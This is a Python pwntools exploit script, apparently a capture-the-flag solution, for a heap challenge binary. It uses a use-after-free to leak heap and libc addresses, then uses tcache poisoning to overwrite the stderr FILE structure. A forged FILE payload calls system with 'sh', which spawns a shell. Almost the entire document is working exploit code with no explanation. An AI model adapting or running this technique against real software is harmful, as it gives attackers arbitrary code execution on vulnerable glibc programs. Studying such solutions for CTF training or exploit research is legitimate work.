from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def alloc(idx, size, data):
    sla(b'> ', b'1')
    sla(b'idx?: ', str(idx).encode())
    sla(b'size?: ', str(size).encode())
    sa(b'data?: ', data)

def view(idx):
    sla(b'> ', b'2')
    sla(b'idx?: ', str(idx).encode())

def del_idx(idx):
    sla(b'> ', b'3')
    sla(b'idx?: ', str(idx).encode())

def edit(idx, data):
    sla(b'> ', b'4')
    sla(b'idx?: ', str(idx).encode())
    sa(b'new data?: ', data)

def main():
    alloc(1, 0x480, b'B'*0x480)
    alloc(0, 0x408, b'A'*0x408)
    del_idx(0)
    view(0)
    chall.recvuntil(b'meow: ')
    heap_leak = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Heap leak: {hex(heap_leak)}")

    del_idx(1)
    view(1)
    chall.recvuntil(b'meow: ')
    libc.address = int.from_bytes(chall.recv(8), 'little') - 0x211b20
    log.info(f"Libc leak: {hex(libc.address)}")
    target = libc.sym['_IO_2_1_stderr_']
    log.info(f"Target addr: {hex(target)}")
    edit(0, p(target ^ heap_leak))
    alloc(0, 0x408, p(libc.sym['system']) * (0x400 >> 3))
    payload = p(0xfbad0887, 32) + b';sh;'
    payload += p(libc.address + 0x212563) * 3
    payload += p(libc.address + 0x212564) * 5
    # payload += p(0) * 8
    payload += p(0xdeadbeef)
    payload += p(0xdeaddead)
    payload += p(0) * 2
    payload += p(libc.sym['_IO_2_1_stderr_'])
    payload += p(2)
    payload += p(0xffffffffffffffff) + p(0)
    payload += p(libc.address + 0x213780)
    payload += p(0xffffffffffffffff) + p(0)
    payload += p(libc.sym['_IO_2_1_stderr_']) #p(libc.address + 0x2116e0)
    payload += p(0) * 2
    payload += p(libc.sym['_IO_list_all'])
    payload += p(0) * 3
    payload += p(libc.address + 0x210270 - 0x60)
    payload += p((heap_leak << 12) + 0x800)
    alloc(1, 0x408, payload)
    sl(b'5')
    sl(b'ls -la')
    check()

if __name__ == "__main__":
    main()
